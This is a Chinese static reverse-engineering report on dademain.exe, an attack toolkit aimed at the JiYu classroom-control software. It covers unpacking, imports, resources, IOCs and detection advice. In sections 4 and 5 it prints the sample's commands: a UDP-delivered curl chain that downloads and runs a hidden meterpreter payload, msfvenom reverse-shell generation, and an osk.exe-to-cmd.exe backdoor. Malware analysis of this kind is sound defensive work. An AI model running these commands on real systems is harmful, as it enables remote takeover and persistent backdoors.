# dademain.exe 恶意样本静态逆向分析报告

> 样本：`D:\MyGitProjects\JiYuKiller\_src\dademain_repo\dademain.exe`（1,908,224 字节）
> 分析方式：纯静态（pefile + 手工 UPX 4.x 变体脱壳 + LZMA 解压 + 字符串/脚本全文提取）
> 分析日期：2026-12-05

---

## 0. 结论摘要

**dademain.exe 是一个针对"极域电子教室"（Mythware JiYu / StudentMain.exe）的攻击工具箱/黑客工具**（自称 "极域工具箱 v1.0.0.0"，作者 0dade）。内置约 20 个功能：杀极域学生端进程、防火墙脱控、UDP 重放攻击（远程关机/重启/蓝屏/伪造教师消息/远程执行 cmd 命令）、Metasploit 反弹木马生成与投递、把屏幕键盘 osk.exe 替换为 cmd.exe 的系统后门部署、HTTP 文件共享。样本用**改造过的 UPX 4.x 加壳**（抹除 "UPX!" 魔数、篡改入口点、LZMA 压缩）。它不是极域官方软件，而是第三方针对极域协议/学生端的对抗+攻击工具，具备明确的远程控制与后门能力，属高危恶意工具。

---

## 1. 样本概况与 PE 总览

| 项目 | 值 |
|---|---|
| MD5 | `EEFDA5519124F2F0BFDBD2D08C7D6875` |
| SHA256 | `7A608E3316BED04F5F6753D0548E694E4DADA5C6ACC469896538E835EB2A78D5` |
| 大小 | 1,908,224 字节 (0x1D1E00) |
| 架构 | x64 (AMD64, Machine=0x8664) |
| 编译时间戳 | 0x6AD48E2B → **2026-10-23 07:52:21 UTC**（2026-10-23，未来时间戳，真实构建时间无法由此确认） |
| 入口点 | RVA 0x789B50（**被壳篡改**，真实 stub 解压入口在 file 0x18DD50） |
| ImageBase | 0x140000000 |
| 子系统 | GUI (Windows CUI/GUI=3) |
| 节区 | UPX0 (VSize=0x5FB000, RawSize=0) / UPX1 (RawOff=0x400, RawSize=0x18E800) / .rsrc (RawOff=0x18EA00, RawSize=0x43400) |
| 熵 | UPX1 压缩流 7.5-8.0；.rsrc 4-4.7（资源数据）；尾部导入目录/版本信息为明文 |
| 壳 | **UPX 4.2.4 变体**（见 §2） |
| 导出表 | 无 |

**版本资源**（明文，file 0x7CD67C）：CompanyName=`dade`，FileDescription/ProductName=`dademain.exe`，FileVersion=`1.0.0.0`，LegalCopyright=`powered by dade!`，Comments=`dade`。
**清单**：`requestedExecutionLevel = asInvoker`（自身不请求提权，提权动作通过附带的批处理用 PowerShell `RunAs` 完成）。

## 2. 壳分析（UPX 4.x 改造版）

- 节区名 UPX0/UPX1 与 stub 结构（导入重建、amd64 CALL/JMP filter 0x49、TLS 回调链、reloc 字节流）与 **UPX 4.2.4 amd64-win64.pe.S** 完全一致。
- **反脱壳改造**：
  1. 压缩流头部 32 字节 PackHeader 被抹除（无 "UPX!" 魔数，version/format/method/level/u_len/c_len 等字段被破坏），`upx -d` 直接失效；
  2. PE 头 EntryPoint 被改成 0x789B50（指向 stub 后半段的 filter 循环体），**真正的解压入口在 file 0x18DD50**（`push rbx/rsi/rdi/rbp` PEMAIN01 特征）；
  3. 三份 NRV 解压器（NRV2B/2D/2E）在 stub 中**均未链接**（NO_METHOD_CHECK 布局），实际算法为 **LZMA**。
- **解压参数（实测恢复）**：压缩流起点 = **file 0x225**（在 PE 头内部），长度 0x18DB21，输出 0x787A46 字节；LZMA 参数：`lc=3, lp=0, pb=2`，字典 2^24。用 Python `lzma.FORMAT_RAW + FILTER_LZMA1` 直接解出原镜像（产出物 `_analysis/_out_lzma_main.bin`）。
- 解压后原程序 OEP = **0x1400111FF**（stub 尾部 `jmp rel32`），验证通过（该处为合法函数代码）。
- stub 尾部还含有资源分块表（17 条 RT_RCDATA 记录）、reloc 流、资源名 UTF-16 表。

## 3. 导入表摘要（解压后原程序，219 个 API）

| 类别 | API（节选） | 行为含义 |
|---|---|---|
| 网络 Winsock | socket/bind/listen/accept/send/sendto/recv/closesocket/htonl/htons/inet_ntop/inet_pton/getaddrinfo/freeaddrinfo/gethostname/GetAdaptersInfo | HTTP 服务 + UDP 收发（重放攻击） |
| 进程控制 | OpenProcess/SuspendThread/ResumeThread/GetThreadContext/SetThreadContext/TerminateProcess/DuplicateHandle/GetCurrentProcess | 进程注入/控制能力 |
| 提权 | OpenProcessToken/LookupPrivilegeValueW（UTF-16 串中） | 令牌权限调整 |
| 反调试 | IsDebuggerPresent/OutputDebugStringA | 反调试 |
| 命令执行 | system/popen | 执行外部命令 |
| 文件 | CreateFileW/DeleteFileW/MoveFileExW/CreateHardLinkW/GetDiskFreeSpaceExW/_wfindfirst64/_wfindnext64/wmkdir/wchmod/wopen | 文件遍历/部署 |
| CRT | _beginthreadex/setjmp/longjmp/rand_s/_msvcrt_assert 等 | 多线程、C++ |

编译器指纹：**MinGW-w64 GCC + UCRT**（COFF `.text$_ZN...` 节区、libstdc++ 符号、gcc.gnu.org/bugs 串、`__acrt_iob_func`）。

## 4. 资源清单（RT_RCDATA，15 个工具 + 说明）

| 资源 | 部署路径 | 用途 |
|---|---|---|
| README_HTML (168KB) | 内置帮助页 | 工具说明书（已完整提取，见 `_analysis/readme_extracted.html`） |
| TOOLFILE_100 | .dade | 数据文件 |
| TOOLFILE_101 | XD.bat | 整蛊：彩虹色 cmd 无限 `dir /s /a C:\` 刷屏 |
| TOOLFILE_102 | break.bat | 杀极域：`taskkill /F /im StudentMain.exe` |
| TOOLFILE_103 | hack.bat | 一键布控：起 miniweb(8000 端口)→server.bat(msfvenom 生成 shell.exe)→udpatk 向目标投递下载命令 |
| TOOLFILE_104 | install.bat | 工具箱安装器（复制到指定目录） |
| TOOLFILE_105 | install_setup.bat | 生成"一键部署"脚本 |
| TOOLFILE_106 | rainbow~.bat | 彩虹色循环整蛊 |
| TOOLFILE_107 | setup.bat | 一键部署（见 §5 后门） |
| TOOLFILE_108 | 一键部署.bat | 同上（中文名） |
| TOOLFILE_109 | bin/miniweb.exe | 迷你 HTTP 文件服务器（约 2.6MB，UPX 壳，`-d 目录` 参数） |
| TOOLFILE_110 | bin/udpatk.exe | UDP 攻击器（约 3.5MB，UPX 壳，`-c "命令"` 参数，导入 htonl/GetAdaptersInfo） |
| TOOLFILE_111 | server/server.bat | msfconsole 监听器：生成 msf.txt（exploit/multi/handler + windows/meterpreter/reverse_tcp LHOST=本机IP LPORT=4444）并启动 |
| TOOLFILE_112 | server/这里放木马控制端.txt | 占位说明（作者明示此目录放木马控制端） |
| TOOLFILE_113 | shell/gen.bat | `msfvenom -p windows/meterpreter/reverse_tcp LHOST=%LocalIP% LPORT=4444 -f exe -o shell.exe` 生成被控木马 |
| TOOLFILE_114 | shell/这里放木马被控端.txt | 占位说明（作者明示此目录放木马被控端） |
| TOOLS_MANIFEST | — | 上表清单 + "详情参考 readme.html" |

## 5. 关键字符串与行为推断

### 5.1 作者与分发信息
`https://github.com/0dade/dademain.exe`、`https://github.com/0dade`、`https://space.bilibili.com/3537108612417977`、`https://www.bilibili.com/video/BV14TKa6JEkz`、`https://windows.metasploit.com/`（提示安装 Metasploit）、`powered by dade!`。

### 5.2 木马投递链（hack.bat @out 0x199e50 全文）
```
LocalIP ← powershell 取本机 IPv4
start bin\miniweb.exe -d "shell"          # 8000 端口托管 shell.exe
start server\server.bat                   # msfvenom 生成木马 + msfconsole 监听 4444
:loop
  bin\udpatk.exe -c "cmd /c curl -o C:\svchost.exe -O http://%LocalIP%:8000/shell.exe && attrib +s +h C:\svchost.exe && start C:\svchost.exe"
```
即：**通过极域 UDP 命令通道（udpatk）向目标机器投递命令 → 下载 meterpreter 木马伪装成隐藏的 C:\svchost.exe → 执行 → 反弹回 4444**。

### 5.3 系统后门部署（setup.bat/一键部署.bat @out 0x19b400 全文）
```
net session 检测管理员 → powershell RunAs 提权
takeown /F C:\Windows\System32\osk.exe
icacls osk.exe /grant Administrators:F
copy osk.exe %USERPROFILE%\Desktop\osk.exe     # 备份
copy cmd.exe C:\Windows\System32\osk.exe       # 屏幕键盘替换为 cmd
copy dademain.exe C:\Windows\System32\dademain.exe
start C:\Windows\System32\dademain.exe
```
自述用途（readme.html FAQ）：**锁屏页（Win+L）开屏幕键盘即弹出 cmd 窗口；Win+R 输入 dademain.exe 即可启动工具箱**——标准 UAC/锁屏后门手法。

### 5.4 极域对抗（readme.html 工具列表全文）
内置 20 工具，分类：**安装与部署**（工具安装/安装部署/本机部署）、**脱控功能**（关闭极域=杀 StudentMain.exe 进程；一键脱控=**防火墙拦截极域数据包**；恢复极域）、**重放攻击**（关机打击/重启打击/蓝屏打击/发送消息=伪造教师右下角消息/弹窗消息/发送命令=**目标执行 cmd 命令、无回显、20 秒间隔限制**/生成被控/开启控制/一键布控）、**极域小工具**（原版程序=开启 udpAtk 并显示帮助）、**系统小工具**（System32 下管理员权限 cmd；web 文件共享默认 80 端口）、**神秘小工具**（2 个未公开）。
主程序特性：`Ctrl+Shift+D` 窗口置顶/隐藏——**用于把自己的窗口盖在极域全屏广播之上**。

### 5.5 反分析特征
eula.txt 机制（首次运行要求在同目录 eula.txt 末尾写 `eula=true` 才放行，自述"喜欢暗戳戳搞点神秘小操作"）；IsDebuggerPresent 反调试；"报毒是正常的~ 先加入信任区，不行建议直接踹飞杀毒软件"（readme 原文，作者明示规避 AV）。

## 6. 与极域/机房管理的关系判定

- 搜索 "JiYu/极域/Student/Teacher/7000/Mythware" 全部命中均出现在上述极域攻击/对抗上下文中（`StudentMain.exe` 为极域学生端进程名）。
- **关系：第三方攻击工具**。它不是极域产品、不是极域补丁，而是利用极域电子教室的 UDP 协议做**重放攻击**（伪造教师指令：关机/重启/蓝屏/弹消息/执行命令）+ 对抗学生端控制（杀进程/防火墙断网/窗口置顶）+ 借此通道**植入 Metasploit 木马**的工具箱。
- 附带的 miniweb.exe（HTTP 文件服务）与 udpatk.exe（UDP 攻击器）与主程序同壳同源（同样 UPX 4.x 改造壳、同样 2026-10 时间戳），构成完整攻击套件。
- 与 JiYuTrainer 类工具（极域脱控小工具）功能同源但远超其范围：JiYuTrainer 类通常只做本机脱控，本样本额外具备**面向全机房的远程攻击与木马布控**能力。

## 7. IOC 与检测建议

- 文件哈希：MD5 `EEFDA5519124F2F0BFDBD2D08C7D6875`，SHA256 `7A608E3316BED04F5F6753D0548E694E4DADA5C6ACC469896538E835EB2A78D5`
- 落地痕迹：`C:\Windows\System32\dademain.exe`、`C:\Windows\System32\osk.exe`（被替换为 cmd）、桌面 `osk.exe` 备份、`C:\svchost.exe`（隐藏属性木马）
- 网络：80/8000 端口 HTTP 托管、4444 端口 meterpreter 反弹、局域网 UDP 重放风暴
- 行为：msfvenom/msfconsole 调用、curl 下载执行、防火墙规则改动（netsh）、StudentMain.exe 被杀
- 检测：监控 `curl -o C:\svchost.exe` 类命令行、osk.exe 哈希变化、非 Microsoft 签名的 System32 新文件、udpatk/miniweb 进程。

---

## 附录：脱壳复现方法

```python
import lzma
data = open('dademain.exe','rb').read()
# stub PEMAIN01 @file 0x18DD50: lea rsi,[rip-0x18DB36] → src=file 0x225, len=0x18DB21
# UPX LZMA 头 @file 0x225: 1a 03 → lc=3,lp=0,pb=2, dict=1<<24
hdr = data[0x225:0x227]
stream = data[0x227:0x227+0x18DB21-2]
f = lzma._decode_filter_properties(lzma.FILTER_LZMA1, bytes([0x5d,0x00,0x00,0x01,0x00]))
filters = [{'id': lzma.FILTER_LZMA1, 'dict_size': 1<<24, 'lc': 3, 'lp': 0, 'pb': 2}]
out = lzma.decompress(stream, format=lzma.FORMAT_RAW, filters=filters)
open('unpacked.bin','wb').write(out)   # 0x787A46 字节，out[0] 对应原 RVA 0x1000
```

分析产物：
- `_analysis/_out_lzma_main.bin` —— 脱壳后的原程序镜像
- `_analysis/readme_extracted.html` —— 内置帮助页全文
- `_analysis/_tmp_*.py` —— 本次分析使用的脚本
